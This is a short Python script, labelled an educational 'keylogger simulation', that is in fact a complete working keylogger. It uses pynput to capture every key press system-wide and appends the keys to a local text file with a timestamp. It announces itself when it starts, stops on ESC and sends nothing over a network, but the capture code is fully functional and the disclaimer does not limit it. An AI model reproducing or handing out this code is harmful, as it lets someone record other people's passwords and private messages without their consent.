"""
Basic Keylogger Simulation
Educational use only.

What it does:
- Captures keystrokes locally
- Saves them to a text file
- Demonstrates security risks of keylogging

IMPORTANT:
- Do NOT use on other people
- Do NOT deploy online
"""

from pynput import keyboard
from datetime import datetime

LOG_FILE = "keystrokes.txt"

def on_press(key):
    try:
        with open(LOG_FILE, "a") as f:
            f.write(f"{key.char}")
    except AttributeError:
        with open(LOG_FILE, "a") as f:
            f.write(f"[{key}]")

def on_release(key):
    if key == keyboard.Key.esc:
        # Stop listener
        return False

if __name__ == "__main__":
    with open(LOG_FILE, "a") as f:
        f.write("\n\n--- Logging started at "
                + datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                + " ---\n")

    print("Keylogger running...")
    print("Press ESC to stop.")

    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        listener.join()
